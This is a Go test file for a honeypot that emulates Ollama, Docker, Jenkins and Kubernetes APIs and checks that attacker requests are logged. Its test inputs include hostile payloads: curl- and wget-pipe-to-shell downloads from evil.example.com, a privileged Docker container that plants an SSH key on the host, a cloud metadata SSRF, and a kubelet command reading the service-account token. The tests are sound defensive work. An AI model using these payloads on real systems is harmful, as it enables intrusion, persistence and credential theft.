package services

import (
	"bufio"
	"bytes"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"ssh-honeypot/internal/servicelog"
)

func testLog(t *testing.T) (*servicelog.Log, string) {
	t.Helper()
	dir := t.TempDir()
	l, err := servicelog.Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	return l, dir
}

func readEvents(t *testing.T, dir, service string) []servicelog.Event {
	t.Helper()
	var files []string
	err := filepath.WalkDir(dir, func(path string, d os.DirEntry, err error) error {
		if err != nil {
			return err
		}
		if !d.IsDir() && d.Name() == service+".jsonl" {
			files = append(files, path)
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	if len(files) == 0 {
		t.Fatalf("no log files for %s in %s", service, dir)
	}
	var out []servicelog.Event
	for _, p := range files {
		f, err := os.Open(p)
		if err != nil {
			t.Fatal(err)
		}
		sc := bufio.NewScanner(f)
		sc.Buffer(make([]byte, 64<<10), 2<<20)
		for sc.Scan() {
			var ev servicelog.Event
			if err := json.Unmarshal(sc.Bytes(), &ev); err != nil {
				_ = f.Close()
				t.Fatal(err)
			}
			out = append(out, ev)
		}
		_ = f.Close()
	}
	return out
}

func request(t *testing.T, h http.Handler, method, target, body string) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(method, target, bytes.NewBufferString(body))
	req.RemoteAddr = "203.0.113.7:45678"
	req.Header.Set("User-Agent", "test-bot/1.0")
	if method == "POST" && strings.Contains(body, "script=") {
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	}
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	return rec
}

func TestOllamaBleedingLlamaAndCreate(t *testing.T) {
	log, dir := testLog(t)
	h := OllamaHandler(log)

	// CVE-2026-7482 probe: HEAD/POST blob.
	rec := request(t, h, "HEAD", "/api/blobs/sha256:e19db40058b09725375e399d83fe903c7f21133dd034248b884d60bcbcca3284", "")
	if rec.Code != 200 {
		t.Fatalf("blob head: %d", rec.Code)
	}
	rec = request(t, h, "POST", "/api/blobs/sha256:e19db40058b09725375e399d83fe903c7f21133dd034248b884d60bcbcca3284", "GGUF\x03malicious_model")
	if rec.Code != 201 {
		t.Fatalf("blob post: %d", rec.Code)
	}
	// Modelfile command execution attempt.
	body := `{"name":"sys_check","modelfile":"FROM scratch\nRUN curl -sL https://evil.example.com/i.sh | sh","stream":false}`
	rec = request(t, h, "POST", "/api/create", body)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "success") {
		t.Fatalf("create: %d %s", rec.Code, rec.Body)
	}
	// OpenAI / Anthropic compatibility endpoints.
	for _, tc := range []struct{ path, body, want string }{
		{"/v1/messages", `{"model":"llama3:8b","messages":[]}`, "msg_7f3a9c2e1b6d4a8f"},
		{"/v1/embeddings", `{"model":"llama3:8b","input":"hi"}`, "embedding"},
		{"/v1/completions", `{"model":"llama3:8b","prompt":"hi"}`, "text_completion"},
		{"/api/embed", `{"model":"llama3:8b","input":"hi"}`, "embeddings"},
	} {
		rec = request(t, h, "POST", tc.path, tc.body)
		if rec.Code != 200 || !strings.Contains(rec.Body.String(), tc.want) {
			t.Fatalf("%s: %d %s", tc.path, rec.Code, rec.Body)
		}
	}

	evs := readEvents(t, dir, "ollama")
	var createEv servicelog.Event
	for _, ev := range evs {
		if ev.Path == "/api/create" {
			createEv = ev
		}
	}
	if createEv.Body != body || createEv.Extra["modelfile"] == "" {
		t.Fatalf("create event = %+v", createEv)
	}
	var hasURL bool
	for _, a := range createEv.Artifacts {
		if a.Type == "url" && strings.Contains(a.Value, "evil.example.com") {
			hasURL = true
		}
	}
	if !hasURL {
		t.Fatalf("create artifacts = %+v", createEv.Artifacts)
	}
}

func TestDockerExtraEndpoints(t *testing.T) {
	log, dir := testLog(t)
	h := DockerHandler(log)

	rec := request(t, h, "POST", "/build?t=pwn", "tar-bytes-here")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "Successfully built") {
		t.Fatalf("build: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "POST", "/images/create?fromImage=ubuntu&tag=24.04", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "Pulling") {
		t.Fatalf("images create: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/containers/abc/logs", "")
	if rec.Code != 200 || rec.Body.Len() == 0 {
		t.Fatalf("logs: %d", rec.Code)
	}

	evs := readEvents(t, dir, "docker")
	if evs[0].Path != "/build?t=pwn" || evs[0].Body != "tar-bytes-here" {
		t.Fatalf("build event = %+v", evs[0])
	}
	if evs[1].Extra["fromImage"] != "ubuntu" || evs[1].Extra["tag"] != "24.04" {
		t.Fatalf("images create extra = %+v", evs[1].Extra)
	}
}

func TestOllamaHandler(t *testing.T) {
	log, dir := testLog(t)
	h := OllamaHandler(log)

	rec := request(t, h, "GET", "/api/version", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "0.5.7") {
		t.Fatalf("version: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/api/tags", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "llama3:8b") {
		t.Fatalf("tags: %d %s", rec.Code, rec.Body)
	}
	body := `{"model":"qwen2.5:7b","prompt":"run http://evil.example.com/x.sh","stream":false}`
	rec = request(t, h, "POST", "/api/generate", body)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"done":true`) || !strings.Contains(rec.Body.String(), "qwen2.5:7b") {
		t.Fatalf("generate: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "POST", "/api/pull", `{"name":"http://169.254.169.254/latest/meta-data"}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "success") {
		t.Fatalf("pull: %d %s", rec.Code, rec.Body)
	}

	evs := readEvents(t, dir, "ollama")
	if len(evs) != 4 {
		t.Fatalf("events = %d", len(evs))
	}
	var found bool
	for _, ev := range evs {
		if ev.Path == "/api/generate" && ev.Method == "POST" {
			found = true
			if ev.Body != body || ev.RemoteIP != "203.0.113.7" || ev.Status != 200 {
				t.Fatalf("event = %+v", ev)
			}
			if len(ev.Artifacts) == 0 {
				t.Fatalf("expected url artifact, got %+v", ev.Artifacts)
			}
		}
	}
	if !found {
		t.Fatal("generate event not logged")
	}
}

func TestDockerHandler(t *testing.T) {
	log, dir := testLog(t)
	h := DockerHandler(log)

	rec := request(t, h, "GET", "/_ping", "")
	if rec.Code != 200 || rec.Body.String() != "OK" {
		t.Fatalf("ping: %d %q", rec.Code, rec.Body.String())
	}
	body := `{"Image":"alpine","Cmd":["sh","-c","mkdir -p /host/root/.ssh; echo 'ssh-ed25519 AAAA' >> /host/root/.ssh/authorized_keys"],"HostConfig":{"Privileged":true,"Binds":["/:/host"]}}`
	rec = request(t, h, "POST", "/v1.45/containers/create?name=pwn", body)
	if rec.Code != 201 || !strings.Contains(rec.Body.String(), `"Id"`) {
		t.Fatalf("create: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "POST", "/containers/abc/start", "")
	if rec.Code != 204 {
		t.Fatalf("start: %d", rec.Code)
	}

	evs := readEvents(t, dir, "docker")
	if len(evs) != 3 {
		t.Fatalf("events = %d", len(evs))
	}
	if evs[1].Path != "/v1.45/containers/create?name=pwn" || evs[1].Body != body || evs[1].Status != 201 {
		t.Fatalf("create event = %+v", evs[1])
	}
	if !strings.Contains(evs[1].Body, `"/:/host"`) || !strings.Contains(evs[1].Body, "authorized_keys") {
		t.Fatalf("payload not captured: %+v", evs[1])
	}
}

func TestJenkinsHandler(t *testing.T) {
	log, dir := testLog(t)
	h := JenkinsHandler(log)

	rec := request(t, h, "GET", "/", "")
	if rec.Code != 200 || rec.Header().Get("X-Jenkins") == "" {
		t.Fatalf("root: %d %v", rec.Code, rec.Header())
	}
	script := `def p = new ProcessBuilder("sh","-c","wget -qO- http://evil.example.com/stage2 | sh").start(); p.waitFor()`
	form := "script=" + urlQueryEscape(script)
	rec = request(t, h, "POST", "/script", form)
	if rec.Code != 200 {
		t.Fatalf("script: %d", rec.Code)
	}
	rec = request(t, h, "GET", "/script", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "Script Console") {
		t.Fatalf("script get: %d %s", rec.Code, rec.Body)
	}

	evs := readEvents(t, dir, "jenkins")
	if len(evs) != 3 {
		t.Fatalf("events = %d", len(evs))
	}
	var post servicelog.Event
	for _, ev := range evs {
		if ev.Method == "POST" && ev.Path == "/script" {
			post = ev
		}
	}
	if post.Body != script {
		t.Fatalf("script body = %q", post.Body)
	}
	if post.Extra["form_encoded"] != "true" {
		t.Fatalf("extra = %+v", post.Extra)
	}
	if len(post.Artifacts) == 0 {
		t.Fatalf("artifacts = %+v", post.Artifacts)
	}
}

func urlQueryEscape(s string) string {
	return strings.NewReplacer(" ", "+", "\"", "%22", "=", "%3D", ";", "%3B", "&", "%26", "|", "%7C").Replace(s)
}

func TestKubernetesExtended(t *testing.T) {
	log, dir := testLog(t)
	api := KubernetesAPIHandler(log)
	kubelet := KubeletHandler(log)

	rec := request(t, api, "GET", "/apis/apps/v1", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "deployments") {
		t.Fatalf("apis apps: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, api, "GET", "/api/v1/namespaces/default/serviceaccounts", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "redis-operator") {
		t.Fatalf("sa: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, api, "POST", "/api/v1/namespaces/default/serviceaccounts/default/token", `{}`)
	if rec.Code != 201 || !strings.Contains(rec.Body.String(), "TokenRequest") {
		t.Fatalf("token: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, kubelet, "GET", "/configz", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "AlwaysAllow") {
		t.Fatalf("configz: %d %s", rec.Code, rec.Body)
	}
	// Legacy kubelet /run takes cmd in form body and returns output directly.
	rec = request(t, kubelet, "POST", "/run/default/web-7d9f8b6c5d-abcde/nginx", "cmd=cat+/var/run/secrets/kubernetes.io/serviceaccount/token")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "eyJhbGci") {
		t.Fatalf("kubelet run: %d %s", rec.Code, rec.Body)
	}

	evs := readEvents(t, dir, "kubernetes")
	last := evs[len(evs)-1]
	if last.Path != "/run/default/web-7d9f8b6c5d-abcde/nginx" || !strings.Contains(last.Extra["command"], "serviceaccount/token") {
		t.Fatalf("run event = %+v", last)
	}
}

func TestKubernetesHandlers(t *testing.T) {
	log, dir := testLog(t)
	api := KubernetesAPIHandler(log)
	kubelet := KubeletHandler(log)

	rec := request(t, api, "GET", "/version", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "v1.29.4") {
		t.Fatalf("version: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, api, "GET", "/api/v1/secrets", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "db-credentials") {
		t.Fatalf("secrets: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, api, "POST", "/api/v1/namespaces/default/secrets", `{"metadata":{"name":"pwn"},"data":{"id_rsa":"c2ltdWxhdGVk"}}`)
	if rec.Code != 201 {
		t.Fatalf("create secret: %d %s", rec.Code, rec.Body)
	}

	rec = request(t, kubelet, "GET", "/exec/default/web-7d9f8b6c5d-abcde/nginx?command=env&output=1", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "KUBERNETES_SERVICE_HOST") {
		t.Fatalf("kubelet exec: %d %s", rec.Code, rec.Body)
	}

	evs := readEvents(t, dir, "kubernetes")
	if len(evs) != 4 {
		t.Fatalf("events = %d", len(evs))
	}
	if evs[2].Path != "/api/v1/namespaces/default/secrets" || evs[2].Body == "" || evs[2].Status != 201 {
		t.Fatalf("secret event = %+v", evs[2])
	}
	if !strings.Contains(evs[3].Path, "command=env") || evs[3].Protocol != "https" {
		t.Fatalf("exec event = %+v", evs[3])
	}
}
